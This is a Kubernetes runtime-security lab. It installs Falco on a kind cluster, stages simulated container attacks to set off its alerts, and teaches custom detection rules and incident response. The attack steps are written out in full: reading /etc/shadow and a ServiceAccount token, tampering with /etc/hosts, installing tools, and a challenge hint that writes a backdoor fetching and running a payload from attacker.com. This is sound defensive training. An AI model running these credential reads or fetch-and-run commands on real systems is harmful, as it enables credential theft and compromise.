# Lab 4.3: Runtime Security with Falco

## Objectives

By the end of this lab you will be able to:

- Deploy Falco on a kind cluster using Helm
- Trigger Falco alerts through common attack patterns
- Analyze and interpret Falco alert output
- Write custom Falco rules for application-specific threats

## Prerequisites

- Docker installed and running
- `kind` CLI installed (v0.20+)
- `kubectl` CLI installed (v1.30+)
- `helm` CLI installed (v3.12+)
- Familiarity with Kubernetes DaemonSets
- Completion of Labs 4.1 and 4.2 (recommended)

## Estimated Time

**40 minutes**

---

## Part 1: Set Up the Lab Environment

### Step 1 -- Create a kind cluster

```bash
cat <<'EOF' > /tmp/falco-cluster.yaml
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
name: falco-lab
nodes:
  - role: control-plane
  - role: worker
  - role: worker
EOF

kind create cluster --config /tmp/falco-cluster.yaml
```

**Expected output:**

```
Creating cluster "falco-lab" ...
 ✓ Ensuring node image (kindest/node:v1.30.0) 🖼
 ✓ Preparing nodes 📦 📦 📦
 ✓ Writing configuration 📜
 ✓ Starting control-plane 🕹️
 ✓ Installing CNI 🔌
 ✓ Installing StorageClass 💾
 ✓ Joining worker nodes 🚜
Set kubectl context to "kind-falco-lab"
```

### Step 2 -- Verify the cluster

```bash
kubectl get nodes
```

**Expected output:**

```
NAME                      STATUS   ROLES           AGE   VERSION
falco-lab-control-plane   Ready    control-plane   60s   v1.30.0
falco-lab-worker          Ready    <none>          40s   v1.30.0
falco-lab-worker2         Ready    <none>          40s   v1.30.0
```

---

## Part 2: Deploy Falco on the Kind Cluster

Falco is an open-source runtime security tool that detects unexpected behavior in containers and Kubernetes. It operates by monitoring system calls and matching them against a set of rules.

### Exercise 2.1 -- Install Falco using Helm

```bash
# Add the Falco Helm repository
helm repo add falcosecurity https://falcosecurity.github.io/charts
helm repo update
```

**Expected output:**

```
"falcosecurity" has been added to your repositories
Hang tight while we grab the latest from your chart repositories...
...Successfully got an update from the "falcosecurity" chart repository
Update Complete. ⎈Happy Helming!⎈
```

```bash
# Install Falco with settings suitable for kind
# We use the modern eBPF driver and enable JSON output for easy parsing
helm install falco falcosecurity/falco \
  --namespace falco \
  --create-namespace \
  --set falcosidekick.enabled=false \
  --set driver.kind=modern_ebpf \
  --set collectors.kubernetes.enabled=true \
  --set falco.json_output=true \
  --set falco.json_include_output_property=true \
  --set tty=true
```

**Expected output:**

```
NAME: falco
LAST DEPLOYED: ...
NAMESPACE: falco
STATUS: deployed
REVISION: 1
NOTES:
Falco agents are spinning up on each node in your cluster. ...
```

> Note: If the `modern_ebpf` driver does not work in your environment, try `--set driver.kind=modern_ebpf` or fall back to `--set driver.kind=auto`.

### Exercise 2.2 -- Verify Falco is running

```bash
# Check that Falco pods are running on all nodes
kubectl -n falco get pods -o wide
```

**Expected output:**

```
NAME          READY   STATUS    RESTARTS   AGE   IP           NODE
falco-xxxxx   2/2     Running   0          60s   10.244.1.2   falco-lab-worker
falco-yyyyy   2/2     Running   0          60s   10.244.2.2   falco-lab-worker2
falco-zzzzz   2/2     Running   0          60s   10.244.0.5   falco-lab-control-plane
```

```bash
# Verify Falco is a DaemonSet (runs on every node)
kubectl -n falco get daemonset falco
```

**Expected output:**

```
NAME    DESIRED   CURRENT   READY   UP-TO-DATE   AVAILABLE   NODE SELECTOR   AGE
falco   3         3         3       3             3           <none>          90s
```

```bash
# Check Falco logs to confirm it started successfully
kubectl -n falco logs -l app.kubernetes.io/name=falco -c falco --tail=20
```

**Expected output (look for lines like):**

```
{"hostname":"falco-lab-worker","output":"Falco initialized with configuration...","priority":"Informational","rule":"Falco internal: engine started",...}
```

### Exercise 2.3 -- Deploy a target workload

```bash
# Create a namespace for test workloads
kubectl create namespace target-app

# Deploy a web application to trigger alerts on
kubectl -n target-app apply -f - <<'EOF'
apiVersion: apps/v1
kind: Deployment
metadata:
  name: web-app
spec:
  replicas: 1
  selector:
    matchLabels:
      app: web-app
  template:
    metadata:
      labels:
        app: web-app
    spec:
      containers:
        - name: web
          image: nginx:1.26-alpine
          ports:
            - containerPort: 80
          resources:
            requests:
              cpu: 50m
              memory: 64Mi
            limits:
              cpu: 100m
              memory: 128Mi
---
apiVersion: v1
kind: Service
metadata:
  name: web-app
spec:
  selector:
    app: web-app
  ports:
    - port: 80
      targetPort: 80
EOF

kubectl -n target-app wait --for=condition=Ready pod -l app=web-app --timeout=90s
```

---

## Part 3: Trigger Falco Alerts

Falco ships with a comprehensive default ruleset that detects common attack patterns. In this section you will trigger several of these built-in rules.

### Exercise 3.1 -- Trigger alert: Execute a shell in a container

One of the most common attacker actions after gaining access is to spawn a shell inside a running container.

```bash
# Get the name of the target pod
TARGET_POD=$(kubectl -n target-app get pods -l app=web-app -o jsonpath='{.items[0].metadata.name}')

# Exec into the container (this triggers a Falco alert)
kubectl -n target-app exec -it $TARGET_POD -- /bin/sh -c "echo 'Attacker was here' && exit"
```

```bash
# Check Falco logs for the alert
# Wait a few seconds for the event to be processed
sleep 3
kubectl -n falco logs -l app.kubernetes.io/name=falco -c falco --tail=30 | grep -i "terminal shell"
```

**Expected output (JSON formatted):**

```json
{"hostname":"falco-lab-worker","output":"15:30:45.123456789: Notice A shell was spawned in a container with an attached terminal (evt_type=execve user=root user_uid=0 user_loginuid=-1 process=sh proc_exepath=/bin/busybox parent=runc command=sh -c echo 'Attacker was here' && exit terminal=34816 exe_flags=EXE_WRITABLE container_id=abc123 container_image=docker.io/library/nginx container_image_tag=1.26-alpine container_name=web k8s_ns=target-app k8s_pod_name=web-app-xxxxx)","priority":"Notice","rule":"Terminal shell in container","source":"syscall","tags":["T1059","container","maturity_stable","mitre_execution","shell"],"time":"..."}
```

### Exercise 3.2 -- Trigger alert: Read sensitive files

```bash
# Read /etc/shadow from inside the container (triggers Falco alert)
kubectl -n target-app exec $TARGET_POD -- cat /etc/shadow
```

```bash
# Check Falco logs for the sensitive file read alert
sleep 3
kubectl -n falco logs -l app.kubernetes.io/name=falco -c falco --tail=30 | grep -i "sensitive"
```

**Expected output:**

```json
{"hostname":"falco-lab-worker","output":"15:31:10.123456789: Warning Sensitive file opened for reading by non-trusted program (file=/etc/shadow gparent=containerd-shim ggparent=systemd gggparent=<NA> evt_type=openat user=root user_uid=0 user_loginuid=-1 process=cat proc_exepath=/bin/busybox parent=sh command=cat /etc/shadow terminal=34816 container_id=abc123 container_image=docker.io/library/nginx container_image_tag=1.26-alpine container_name=web k8s_ns=target-app k8s_pod_name=web-app-xxxxx)","priority":"Warning","rule":"Read sensitive file untrusted","source":"syscall","tags":["T1555","container","filesystem","host","maturity_stable","mitre_credential_access"],"time":"..."}
```

### Exercise 3.3 -- Trigger alert: Write to directories below /etc

```bash
# Modify a file in /etc (triggers Falco alert)
kubectl -n target-app exec $TARGET_POD -- sh -c "echo 'malicious entry' >> /etc/hosts"
```

```bash
# Check Falco logs
sleep 3
kubectl -n falco logs -l app.kubernetes.io/name=falco -c falco --tail=30 | grep -i "etc"
```

### Exercise 3.4 -- Trigger alert: Launch suspicious network tools

```bash
# Install and run network tools (simulating reconnaissance)
kubectl -n target-app exec $TARGET_POD -- sh -c "apk add --no-cache curl 2>/dev/null; curl -s http://ifconfig.me 2>/dev/null || echo 'curl complete'"
```

```bash
# Check Falco logs for unexpected outbound connections or package management
sleep 3
kubectl -n falco logs -l app.kubernetes.io/name=falco -c falco --tail=30 | grep -iE "package|network|connection"
```

### Exercise 3.5 -- Trigger alert: Contact the Kubernetes API from within a container

```bash
# Try to access the Kubernetes API server from within a pod
kubectl -n target-app exec $TARGET_POD -- sh -c \
  "wget -q -O- --no-check-certificate https://kubernetes.default.svc/api 2>&1 | head -5"
```

```bash
# Check Falco logs
sleep 3
kubectl -n falco logs -l app.kubernetes.io/name=falco -c falco --tail=30 | grep -iE "k8s|api"
```

---

## Part 4: Analyze Falco Alert Output

### Exercise 4.1 -- Understand the Falco alert structure

Collect all recent alerts and analyze them.

```bash
# Get all Falco alerts from the last few minutes (JSON format)
kubectl -n falco logs -l app.kubernetes.io/name=falco -c falco --since=10m | \
  grep '"rule"' | head -10
```

Each Falco alert contains the following fields:

| Field | Description |
|-------|-------------|
| `time` | Timestamp of the event |
| `rule` | Name of the Falco rule that triggered |
| `priority` | Severity level (Emergency, Alert, Critical, Error, Warning, Notice, Informational, Debug) |
| `output` | Human-readable description of the event |
| `source` | Event source (syscall, k8s_audit, plugin) |
| `tags` | MITRE ATT&CK tags and other classifications |

### Exercise 4.2 -- Parse and categorize alerts

```bash
# Extract unique rules that fired
kubectl -n falco logs -l app.kubernetes.io/name=falco -c falco --since=10m | \
  grep '"rule"' | \
  python3 -c "
import sys, json
rules = set()
for line in sys.stdin:
    line = line.strip()
    if not line:
        continue
    try:
        data = json.loads(line)
        rules.add(data.get('rule', 'unknown'))
    except json.JSONDecodeError:
        pass
for r in sorted(rules):
    print(r)
"
```

**Expected output (your list may vary):**

```
Read sensitive file untrusted
Terminal shell in container
Write below etc
Launch Package Management Process in Container
Contact K8S API Server From Container
```

### Exercise 4.3 -- Map alerts to MITRE ATT&CK

```bash
# Extract MITRE ATT&CK technique IDs from alerts
kubectl -n falco logs -l app.kubernetes.io/name=falco -c falco --since=10m | \
  grep '"rule"' | \
  python3 -c "
import sys, json
techniques = {}
for line in sys.stdin:
    line = line.strip()
    if not line:
        continue
    try:
        data = json.loads(line)
        rule = data.get('rule', 'unknown')
        tags = data.get('tags', [])
        mitre_tags = [t for t in tags if t.startswith('T')]
        if mitre_tags:
            techniques[rule] = mitre_tags
    except json.JSONDecodeError:
        pass
for rule, tags in sorted(techniques.items()):
    print(f'{rule}: {", ".join(tags)}')
"
```

**Expected output:**

```
Read sensitive file untrusted: T1555
Terminal shell in container: T1059
```

### Question 4.1

> For each triggered alert, answer:
>
> 1. What MITRE ATT&CK tactic does it belong to?
> 2. What would be the appropriate incident response action?
> 3. What preventive control could stop this behavior?

---

## Part 5: Create Custom Falco Rules

### Exercise 5.1 -- Understand the Falco rule structure

A Falco rule consists of three components:

```yaml
- rule: <name>           # Unique name for the rule
  desc: <description>    # What the rule detects
  condition: <filter>    # Sysdig filter expression
  output: <message>      # Alert message with field substitutions
  priority: <level>      # Alert priority
  tags: [<tags>]         # Classification tags
```

### Exercise 5.2 -- Create a custom rule to detect writes to /tmp

```bash
# Create a custom rules ConfigMap
kubectl -n falco apply -f - <<'EOF'
apiVersion: v1
kind: ConfigMap
metadata:
  name: falco-custom-rules
  namespace: falco
data:
  custom-rules.yaml: |
    - rule: Write to Tmp Directory in Container
      desc: Detects when a process writes a file to the /tmp directory in a container. This can indicate an attacker staging tools or data for exfiltration.
      condition: >
        evt.type in (open, openat, openat2) and
        evt.is_open_write=true and
        fd.name startswith /tmp/ and
        container.id != host and
        not proc.name in (nginx, node, java, python3)
      output: >
        File written to /tmp in container
        (file=%fd.name user=%user.name user_uid=%user.uid process=%proc.name
        command=%proc.cmdline container_id=%container.id
        container_name=%container.name
        k8s_ns=%k8s.ns.name k8s_pod_name=%k8s.pod.name
        image=%container.image.repository:%container.image.tag)
      priority: WARNING
      tags: [container, filesystem, mitre_execution, T1105]

    - rule: Unexpected Outbound Connection from Web Container
      desc: Detects when a web container makes an outbound connection to an unexpected port. Web containers should typically only receive inbound connections.
      condition: >
        evt.type in (connect) and
        evt.dir = < and
        fd.typechar = 4 and
        fd.ip != "0.0.0.0" and
        container.id != host and
        k8s.ns.name = target-app and
        not fd.sport in (80, 443, 53)
      output: >
        Unexpected outbound connection from web container
        (connection=%fd.name user=%user.name process=%proc.name
        command=%proc.cmdline container_id=%container.id
        k8s_ns=%k8s.ns.name k8s_pod_name=%k8s.pod.name)
      priority: WARNING
      tags: [container, network, mitre_command_and_control, T1071]

    - rule: Process Running as Root in Production Namespace
      desc: Detects processes running as root (UID 0) in namespaces labeled as production.
      condition: >
        spawned_process and
        user.uid = 0 and
        container.id != host and
        k8s.ns.name in (target-app, production, prod)
      output: >
        Process running as root in production namespace
        (user=%user.name uid=%user.uid process=%proc.name
        command=%proc.cmdline container_id=%container.id
        k8s_ns=%k8s.ns.name k8s_pod_name=%k8s.pod.name)
      priority: NOTICE
      tags: [container, process, mitre_privilege_escalation, T1548]
EOF
```

### Exercise 5.3 -- Apply the custom rules

```bash
# Upgrade Falco to include the custom rules
helm upgrade falco falcosecurity/falco \
  --namespace falco \
  --reuse-values \
  --set "falco.rules_files[0]=/etc/falco/falco_rules.yaml" \
  --set "falco.rules_files[1]=/etc/falco/rules.d/custom-rules.yaml"
```

Alternatively, mount the ConfigMap directly:

```bash
# Restart Falco to pick up changes (simplest approach for a lab)
kubectl -n falco rollout restart daemonset falco

# Wait for Falco to be ready
kubectl -n falco rollout status daemonset falco --timeout=120s
```

**Expected output:**

```
daemonset "falco" successfully rolled out
```

### Exercise 5.4 -- Test the custom rules

```bash
# Get the new target pod name (it may have changed after the Falco restart)
TARGET_POD=$(kubectl -n target-app get pods -l app=web-app -o jsonpath='{.items[0].metadata.name}')

# Trigger the "Write to Tmp" rule
kubectl -n target-app exec $TARGET_POD -- sh -c "echo 'staged payload' > /tmp/payload.sh"
```

```bash
# Trigger the "Process Running as Root" rule
kubectl -n target-app exec $TARGET_POD -- whoami
```

```bash
# Check for custom rule alerts
sleep 5
kubectl -n falco logs -l app.kubernetes.io/name=falco -c falco --tail=30 | \
  grep -iE "tmp|root in production|unexpected outbound"
```

### Question 5.1

> Write a custom Falco rule that detects:
>
> 1. A container that modifies its own binary (self-modification)
> 2. A process that opens a network socket on port 4444 (common reverse shell port)
>
> Provide the full rule YAML for each.

---

## Challenge Exercise

### Detect and Respond to a Simulated Container Compromise

Simulate a full container compromise attack chain and use Falco to detect each stage.

**Attack scenario:**

1. An attacker gains a shell in a web container (initial access)
2. They read sensitive files for credentials (credential access)
3. They install network tools (execution)
4. They make an outbound connection to an external server (command and control)
5. They attempt to access the Kubernetes API (lateral movement)
6. They write a backdoor script (persistence)

Your tasks:

1. Execute each stage of the attack against the target-app deployment.
2. For each stage, identify the Falco rule that fires.
3. Map each stage to the MITRE ATT&CK framework.
4. Write a custom Falco rule for any stage that is NOT detected by the default ruleset.
5. Create an incident response runbook that describes how to respond to each alert.

<details>
<summary>Hint</summary>

Execute the attack stages in sequence:

```bash
TARGET_POD=$(kubectl -n target-app get pods -l app=web-app -o jsonpath='{.items[0].metadata.name}')

# Stage 1: Initial access (shell in container)
kubectl -n target-app exec -it $TARGET_POD -- /bin/sh

# Stage 2: Credential access (inside the shell)
cat /etc/shadow
cat /var/run/secrets/kubernetes.io/serviceaccount/token

# Stage 3: Install tools
apk add --no-cache curl wget nmap

# Stage 4: Outbound connection
curl http://ifconfig.me

# Stage 5: API server access
wget -qO- --no-check-certificate https://kubernetes.default.svc/api

# Stage 6: Backdoor
echo '#!/bin/sh\nwget -q http://attacker.com/payload | sh' > /tmp/backdoor.sh
chmod +x /tmp/backdoor.sh

exit
```

Then analyze the Falco logs to map each stage.
</details>

<details>
<summary>Solution</summary>

**Attack execution and alert mapping:**

```bash
TARGET_POD=$(kubectl -n target-app get pods -l app=web-app -o jsonpath='{.items[0].metadata.name}')

# Stage 1: Initial access
kubectl -n target-app exec $TARGET_POD -- /bin/sh -c "echo stage1"
```

```bash
# Stage 2: Credential access
kubectl -n target-app exec $TARGET_POD -- cat /etc/shadow
kubectl -n target-app exec $TARGET_POD -- cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

```bash
# Stage 3: Install tools
kubectl -n target-app exec $TARGET_POD -- sh -c "apk add --no-cache curl 2>&1 | tail -3"
```

```bash
# Stage 4: Outbound connection
kubectl -n target-app exec $TARGET_POD -- sh -c "curl -s -m 5 http://ifconfig.me 2>/dev/null || echo 'connection attempted'"
```

```bash
# Stage 5: API server access
kubectl -n target-app exec $TARGET_POD -- sh -c \
  "wget -qO- --no-check-certificate https://kubernetes.default.svc/api 2>&1 | head -3"
```

```bash
# Stage 6: Backdoor creation
kubectl -n target-app exec $TARGET_POD -- sh -c "echo '#!/bin/sh' > /tmp/backdoor.sh && chmod +x /tmp/backdoor.sh"
```

```bash
# Collect and analyze all alerts
sleep 5
echo "=== All Falco alerts from the attack ==="
kubectl -n falco logs -l app.kubernetes.io/name=falco -c falco --since=5m | \
  grep '"rule"' | \
  python3 -c "
import sys, json
for line in sys.stdin:
    line = line.strip()
    if not line:
        continue
    try:
        data = json.loads(line)
        rule = data.get('rule', 'unknown')
        priority = data.get('priority', 'unknown')
        tags = data.get('tags', [])
        print(f'[{priority}] {rule} -- Tags: {tags}')
    except json.JSONDecodeError:
        pass
"
```

**Expected alert mapping:**

| Stage | Attack Phase | MITRE Tactic | Falco Rule | Priority |
|-------|-------------|--------------|------------|----------|
| 1 | Shell in container | Execution (TA0002) | Terminal shell in container | Notice |
| 2 | Read /etc/shadow | Credential Access (TA0006) | Read sensitive file untrusted | Warning |
| 2 | Read SA token | Credential Access (TA0006) | Read sensitive file untrusted | Warning |
| 3 | Install curl | Execution (TA0002) | Launch Package Management Process in Container | Error |
| 4 | Outbound curl | Command and Control (TA0011) | Unexpected outbound connection (custom) | Warning |
| 5 | Contact K8s API | Discovery (TA0007) | Contact K8S API Server From Container | Notice |
| 6 | Write backdoor | Persistence (TA0003) | Write to Tmp Directory in Container (custom) | Warning |

**Incident response runbook:**

```
INCIDENT RESPONSE: Container Compromise

1. DETECTION
   - Alert received from Falco
   - Identify the affected pod, namespace, and node

2. CONTAINMENT (Immediate)
   # Isolate the pod by applying a deny-all NetworkPolicy
   kubectl -n <namespace> apply -f - <<EOF
   apiVersion: networking.k8s.io/v1
   kind: NetworkPolicy
   metadata:
     name: emergency-isolate-<pod-label>
   spec:
     podSelector:
       matchLabels:
         app: <affected-app>
     policyTypes:
       - Ingress
       - Egress
   EOF

3. EVIDENCE COLLECTION
   # Capture pod details before deletion
   kubectl -n <namespace> get pod <pod-name> -o yaml > evidence-pod.yaml
   kubectl -n <namespace> logs <pod-name> > evidence-logs.txt
   kubectl -n <namespace> describe pod <pod-name> > evidence-describe.txt

4. ERADICATION
   # Delete the compromised pod (the Deployment will create a clean replacement)
   kubectl -n <namespace> delete pod <pod-name>

5. RECOVERY
   # Rotate the ServiceAccount token
   kubectl -n <namespace> delete secret <sa-token-secret>

   # Verify the new pod is clean
   kubectl -n <namespace> get pods -l app=<affected-app>

6. LESSONS LEARNED
   - Review how the initial access was gained
   - Implement preventive controls (Pod Security Standards, NetworkPolicies)
   - Update Falco rules if gaps were identified
```

</details>

---

## Cleanup

```bash
# Delete the kind cluster
kind delete cluster --name falco-lab

# Clean up Helm repository (optional)
helm repo remove falcosecurity
```

**Expected output:**

```
Deleting cluster "falco-lab" ...
Deleted nodes: ["falco-lab-control-plane" "falco-lab-worker" "falco-lab-worker2"]
"falcosecurity" has been removed from your repositories
```

---

## Summary

In this lab you learned how to:

- **Deploy Falco** on a kind cluster using Helm with the modern eBPF driver, running as a DaemonSet to monitor all nodes
- **Trigger Falco alerts** through common attack patterns including shell access, sensitive file reads, writing below /etc, and Kubernetes API access
- **Analyze Falco alert output** by parsing JSON-formatted alerts, extracting rule names, priorities, and mapping them to MITRE ATT&CK techniques
- **Create custom Falco rules** using Sysdig filter syntax to detect application-specific threats such as writes to /tmp and outbound connections from web containers

Key takeaways for the KCSA exam:

- **Falco is the de facto standard** for runtime threat detection in Kubernetes environments
- **Runtime security complements** preventive controls -- Pod Security Standards prevent misconfigurations, while Falco detects exploitation at runtime
- **MITRE ATT&CK mapping** helps categorize threats and communicate with security teams using a common language
- **Custom rules** should be created for application-specific behavior that default rules do not cover
- **Incident response** should combine detection (Falco alerts), containment (NetworkPolicies), eradication (pod deletion), and recovery (token rotation)
